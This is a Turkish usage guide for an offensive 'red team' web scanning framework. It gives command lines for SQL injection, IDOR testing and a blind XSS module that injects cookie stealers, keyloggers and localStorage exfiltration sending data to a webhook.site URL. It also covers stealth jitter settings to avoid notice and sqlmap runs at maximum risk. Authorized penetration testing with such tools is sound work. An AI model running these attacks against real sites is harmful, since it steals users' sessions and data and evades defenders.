# 🚀 Advanced Red Team Framework - Kullanım Kılavuzu

## 📋 Hızlı Başlangıç

```bash
# 1. Virtual environment'ı aktifleştir
cd /home/kaan/Desktop/project/offsec/toolswithtool
source venv/bin/activate

# 2. Basit tarama başlat
python3 advanced_orchestrator.py -t https://hedef-site.com
```

---

## 🎯 Temel Kullanım Komutları

### **1. Basit Tarama (Varsayılan)**
```bash
python3 advanced_orchestrator.py -t https://hedef-site.com
```
- **Özellikler**:
  - 50 paralel istek
  - Stealth mode aktif
  - Tüm 4 faz çalışır
  - Otomatik rapor oluşturur

### **2. Düşük Concurrency (Stealth/Dikkat Çekmemek İçin)**
```bash
python3 advanced_orchestrator.py -t https://palis.app -c 30
```
- `-c 30`: Sadece 30 paralel istek
- Daha yavaş ama daha az dikkat çeker
- WAF bypass için ideal

### **3. Yüksek Concurrency (Hızlı Tarama)**
```bash
python3 advanced_orchestrator.py -t https://hedef-site.com -c 100
```
- `-c 100`: 100 paralel istek
- Çok hızlı sonuç
- Güçlü sunucular için

### **4. Blind XSS ile Tarama (Webhook)**
```bash
# Önce webhook.site'den unique URL al
# Örnek: https://webhook.site/abc-123-def-456

python3 advanced_orchestrator.py \
  -t https://hedef-site.com \
  -w https://webhook.site/abc-123-def-456 \
  -c 50
```
- `-w`: Webhook URL'i
- Cookie, localStorage, keylog verileri webhook'a gelir
- Blind XSS detection için zorunlu

### **5. Aggressive Mode (Otomatik SQLMap)**
```bash
python3 advanced_orchestrator.py \
  -t https://hedef-site.com \
  -w https://webhook.site/abc-123 \
  -c 100 \
  -a
```
- `-a`: Aggressive mode
- SQLMap otomatik çalışır (%90+ confidence'da)
- Gecikme minimum
- Bug bounty için ideal

### **6. Timeout ile Sınırlı Test**
```bash
# 3 dakika (180 saniye) timeout
timeout 180 python3 advanced_orchestrator.py -t https://hedef-site.com -c 30

# 5 dakika timeout
timeout 300 python3 advanced_orchestrator.py -t https://hedef-site.com -c 50
```

---

## 🔍 Modül Bazlı Kullanım (Tek Tek Test)

### **1. Sadece JavaScript Analizi**
```bash
python3 modules/js_analyzer.py https://palis.app
```
**Çıktı:**
```
📊 DEEP RECON REPORT
Target: https://palis.app
📁 JavaScript Files: 2
🎯 Discovered Endpoints: 2
🔑 Parameters: 0
🚨 Secrets Found: 1
```

### **2. Sadece SQL Injection Testi**
```bash
python3 modules/advanced_sqli.py "https://site.com/page?id=1"
```
**Ne yapar:**
- Time-based blind SQLi (SLEEP, WAITFOR)
- Error-based detection
- Boolean-based detection
- İstatistiksel analiz

### **3. Sadece Blind XSS Testi**
```bash
python3 modules/blind_xss.py \
  "https://site.com?search=test" \
  https://webhook.site/your-unique-id
```
**Ne yapar:**
- Cookie stealer enjekte eder
- LocalStorage exfil
- Keylogger
- DOM extraction
- Webhook'a veri gönderir

### **4. Sadece Logic Vulnerability Testi**
```bash
python3 modules/logic_tester.py "https://site.com/profile?user_id=100"
```
**Ne yapar:**
- IDOR detection (ID tampering)
- Broken authentication
- Privilege escalation
- Parameter tampering

---

## 📊 Sonuçları Görüntüleme

### **1. JSON Raporu (Tümünü Göster)**
```bash
cat results/report_20251231_032923.json | jq .
```

### **2. Sadece İstatistikler**
```bash
cat results/report_20251231_032923.json | jq '.stats'
```
**Çıktı:**
```json
{
  "duration_seconds": 23.75,
  "total_endpoints_tested": 2,
  "total_vulnerabilities": 0,
  "critical_vulns": 0
}
```

### **3. SQL Injection Bulguları**
```bash
cat results/report_20251231_032923.json | jq '.sqli_findings'
```

### **4. XSS Injections**
```bash
cat results/report_20251231_032923.json | jq '.xss_injections'
```

### **5. Logic Vulnerabilities**
```bash
cat results/report_20251231_032923.json | jq '.logic_vulns'
```

### **6. JS Recon Sonuçları**
```bash
cat results/report_20251231_032923.json | jq '.js_recon'
```

### **7. Live Log Takibi**
```bash
tail -f logs/advanced_20251231_032923.log
```

### **8. Tüm Raporları Listele**
```bash
ls -lh results/
ls -lh logs/
```

---

## 🎓 Gerçek Dünya Kullanım Örnekleri

### **Örnek 1: Statik Web Sitesi (palis.app)**
```bash
# Test komutu
python3 advanced_orchestrator.py -t https://palis.app -c 30

# Sonuç
# [PHASE 1] JavaScript Files: 2
# [PHASE 2] SQL Injection: 0 vulnerabilities
# [PHASE 3] XSS Injected: 0 (no parameters)
# [PHASE 4] Logic Vulns: 0
# ✅ Site güvenli (Cloudflare + Hugo static)
```

### **Örnek 2: Dinamik Web Uygulaması**
```bash
# Webhook al
# Git: https://webhook.site → Unique URL kopyala

# Tam donanımlı tarama
python3 advanced_orchestrator.py \
  -t https://webapp.com \
  -w https://webhook.site/abc-123-def \
  -c 50 \
  -a

# Beklenen çıktı:
# [PHASE 1] 15 JS files, 48 endpoints, 127 parameters
# [PHASE 2] 🚨 2 SQL injection vulnerabilities
# [PHASE 3] 45 XSS payloads injected
# [PHASE 4] 🚨 1 IDOR vulnerability
# 
# Total vulnerabilities: 3
# Critical findings: 2
```

### **Örnek 3: Bug Bounty Hızlı Tarama**
```bash
# Agresif ve hızlı
python3 advanced_orchestrator.py \
  -t https://target.com \
  -w https://webhook.site/xyz \
  -c 100 \
  -a

# 5-10 dakikada sonuç
```

### **Örnek 4: Red Team Stealth Operasyon**
```bash
# Yavaş ve gizli
python3 advanced_orchestrator.py \
  -t https://target.com \
  -c 10

# config.py'de ayarla:
# JITTER_MIN = 3.0
# JITTER_MAX = 10.0
# STEALTH_MODE = True
```

---

## ⚙️ Parametreler ve Açıklamaları

| Parametre | Kısa | Açıklama | Örnek |
|-----------|------|----------|--------|
| `--target` | `-t` | Hedef URL (zorunlu) | `-t https://site.com` |
| `--webhook` | `-w` | Webhook URL (Blind XSS için) | `-w https://webhook.site/abc` |
| `--concurrency` | `-c` | Paralel istek sayısı (varsayılan: 50) | `-c 100` |
| `--aggressive` | `-a` | Aggressive mode (auto SQLMap, no delay) | `-a` |
| `--help` | `-h` | Yardım menüsü | `-h` |

---

## 📁 Dosya Yapısı ve Konumlar

```
toolswithtool/
├── advanced_orchestrator.py          # Ana program (BURADAN BAŞLA)
├── modules/
│   ├── js_analyzer.py                # JS deep recon
│   ├── advanced_sqli.py              # Time-based SQLi
│   ├── blind_xss.py                  # OOB exfiltration
│   └── logic_tester.py               # IDOR/Auth testing
├── results/
│   └── report_YYYYMMDD_HHMMSS.json   # JSON raporlar
├── logs/
│   └── advanced_YYYYMMDD_HHMMSS.log  # Detaylı loglar
├── config.py                         # Konfigürasyon
├── KULLANIM.md                       # Bu dosya
├── ADVANCED_README.md                # Tam dokümantasyon
└── TECHNICAL_SUMMARY.md              # Teknik detaylar
```

---

## 🔧 Konfigürasyon Değişiklikleri

### **config.py Düzenleme**
```bash
nano config.py
```

### **Önemli Ayarlar**

```python
# Webhook URL (Blind XSS için)
C2_WEBHOOK_URL = "http://localhost:8080/exfil"  # Bunu değiştir

# Stealth Mode
STEALTH_MODE = True          # True = gizli, False = hızlı
JITTER_MIN = 1.0            # Minimum gecikme (saniye)
JITTER_MAX = 5.0            # Maximum gecikme (saniye)

# Güvenlik
SAFETY_CONFIG = {
    "require_target_confirmation": True,  # Onay iste
    "allowed_target_ranges": [
        "yilgarhomelab.online",
        "palis.app",
        # Kendi sitelerini ekle
    ]
}
```

---

## 🎯 Kullanım Senaryoları

### **Senaryo 1: İlk Keşif (Recon)**
```bash
# Sadece JS analizi ile başla
python3 modules/js_analyzer.py https://target.com

# Sonuçlara göre karar ver
# Eğer çok endpoint varsa → Full scan
# Eğer az endpoint varsa → Modül bazlı test
```

### **Senaryo 2: Hedefli SQLi Testi**
```bash
# Şüpheli parametreyi buldun
# Örnek: https://target.com/search?q=test

# Sadece SQLi test et
python3 modules/advanced_sqli.py "https://target.com/search?q=test"

# Eğer vulnerable ise → Manuel SQLMap
sqlmap -u "https://target.com/search?q=test" --level=5 --risk=3 --batch
```

### **Senaryo 3: IDOR Avcılığı**
```bash
# Profil sayfası buldun
# Örnek: https://target.com/profile?user_id=123

# Sadece logic testi
python3 modules/logic_tester.py "https://target.com/profile?user_id=123"

# Sonuç:
# 🚨 IDOR: user_id=123 → 124 (87.5% confidence)
```

### **Senaryo 4: Blind XSS Kampanyası**
```bash
# 1. Webhook al
curl https://webhook.site/token

# 2. Tüm input alanlarına payload enjekte et
python3 modules/blind_xss.py \
  "https://target.com/contact?name=test&email=test&msg=test" \
  https://webhook.site/your-token

# 3. Webhook'u izle
# Admin paneline girdiğinde cookie gelecek!
```

---

## 📊 Çıktı Örnekleri

### **Başarılı Tarama Çıktısı**
```
╔══════════════════════════════════════════════════════════════════════╗
║          Advanced Offensive Security Framework v2.0                  ║
║          Zero False Negatives - Behavioral Analysis                  ║
╚══════════════════════════════════════════════════════════════════════╝

[*] Target: https://target.com
[*] Webhook: https://webhook.site/abc123
[*] Concurrency: 50 requests
[*] Mode: STEALTH

======================================================================
[PHASE 1] Deep JavaScript Reconnaissance
======================================================================

[✓] JavaScript Files: 15
[✓] Endpoints Discovered: 48
[✓] Parameters Found: 127
[✓] Secrets Found: 3

[!] API Keys Found:
    → AIzaSyB3K4mF...

======================================================================
[PHASE 2] Advanced SQL Injection Detection
======================================================================

[✓] URLs Tested: 20
[✓] Vulnerabilities Found: 2

[!] SQL INJECTION VULNERABILITIES:

[1] https://target.com/search?q=test
    Parameter: q
    Technique: time-based
    Confidence: 92.3%
    Details: MySQL - Delay detected: 5.12s (expected: 5.00s)

======================================================================
[PHASE 3] Blind XSS & OOB Exfiltration
======================================================================

[✓] Payloads Injected: 45
[!] Reflected Payloads: 8
[*] Monitor webhook: https://webhook.site/abc123

======================================================================
[PHASE 4] Logic Vulnerability Testing
======================================================================

[✓] URLs Tested: 10
[✓] Vulnerabilities Found: 1

[!] LOGIC VULNERABILITIES:

[1] IDOR
    URL: https://target.com/profile?user_id=100
    Parameter: user_id
    Original: 100
    Tampered: 101
    Confidence: 87.5%
    Details: Accessible data with ID=101

======================================================================
[SUMMARY] Attack Results
======================================================================

Duration: 342.56 seconds
Endpoints Tested: 48
Total Vulnerabilities: 3
Critical Findings: 2

By Category:
  SQL Injection: 2
  XSS Injected: 45
  Logic Vulns: 1
  Secrets Found: 3

[✓] Report saved: results/report_20251231_032923.json
[✓] Logs saved: logs/advanced_20251231_032923.log
```

---

## ⚡ Hızlı Referans Komutları

```bash
# En basit kullanım
python3 advanced_orchestrator.py -t https://site.com

# Webhook ile
python3 advanced_orchestrator.py -t https://site.com -w https://webhook.site/abc

# Hızlı ve agresif
python3 advanced_orchestrator.py -t https://site.com -c 100 -a

# Stealth ve yavaş
python3 advanced_orchestrator.py -t https://site.com -c 10

# Timeout ile
timeout 300 python3 advanced_orchestrator.py -t https://site.com

# Modül bazlı
python3 modules/js_analyzer.py https://site.com
python3 modules/advanced_sqli.py "https://site.com?id=1"
python3 modules/blind_xss.py "https://site.com?q=test" https://webhook.site/abc
python3 modules/logic_tester.py "https://site.com/profile?user_id=100"

# Rapor görüntüleme
cat results/report_*.json | jq .
cat results/report_*.json | jq '.stats'
tail -f logs/advanced_*.log
```

---

## 🚨 Yasal Uyarı

```
⚠️  BU ARAÇ SADECE YETKİLİ TESİSLER İÇİN!

✅ YAPILMASI GEREKENLER:
  ✓ Yazılı izin al
  ✓ Kendi sistemlerinde test et
  ✓ Bug bounty programlarında kullan (kapsam dahilinde)
  ✓ Yasal sınırları öğren

❌ YAPILMAMASI GEREKENLER:
  ✗ İzinsiz sistemlere saldırma
  ✗ Üretim sistemlerini onaysız test etme
  ✗ Kapsam sınırlarını ihlal etme
  ✗ Bulduğun açıkları kötüye kullanma

📜 TÜM SORUMLULUK SANA AİTTİR!
```

---

## 🆘 Sorun Giderme

### **Problem: "ModuleNotFoundError: No module named 'httpx'"**
```bash
# Çözüm
source venv/bin/activate
pip install httpx --break-system-packages
```

### **Problem: "Permission denied" hatası**
```bash
# Çözüm
chmod +x advanced_orchestrator.py
chmod +x test_advanced.sh
```

### **Problem: Nmap "TCP/IP fingerprinting requires root" hatası**
```bash
# Normal - sudo olmadan çalışır ama OS detection yapmaz
# Çözüm: Önemli değil, port taraması çalışıyor
```

### **Problem: Webhook'tan veri gelmiyor**
```bash
# Kontrol et:
1. Webhook URL'i doğru mu? (https://webhook.site/...)
2. Payloadlar enjekte edildi mi? (log kontrol et)
3. Hedef site XSS'e açık mı?
```

### **Problem: SQLMap çalışmıyor**
```bash
# SQLMap kurulu mu?
which sqlmap

# Değilse kur
sudo apt install sqlmap
# veya
pip install sqlmap
```

---

## 📚 Ek Kaynaklar

- **Tam Dokümantasyon**: [ADVANCED_README.md](ADVANCED_README.md)
- **Teknik Detaylar**: [TECHNICAL_SUMMARY.md](TECHNICAL_SUMMARY.md)
- **Örnekler**: [EXAMPLES.md](EXAMPLES.md)
- **Konfigürasyon**: [config.py](config.py)

---

## 🎯 En Çok Kullanılan 5 Komut

```bash
# 1. Hızlı tarama
python3 advanced_orchestrator.py -t https://site.com

# 2. Webhook ile blind XSS
python3 advanced_orchestrator.py -t https://site.com -w https://webhook.site/abc

# 3. Aggressive bug bounty
python3 advanced_orchestrator.py -t https://site.com -c 100 -a

# 4. Sadece JS analizi
python3 modules/js_analyzer.py https://site.com

# 5. Rapor görüntüleme
cat results/report_*.json | jq .
```

---

**Framework Hazır! İyi Avcılıklar! 🎯🚀**

**Son Güncelleme**: 31 Aralık 2025
**Versiyon**: 2.0
**Durum**: ✅ Production-Ready
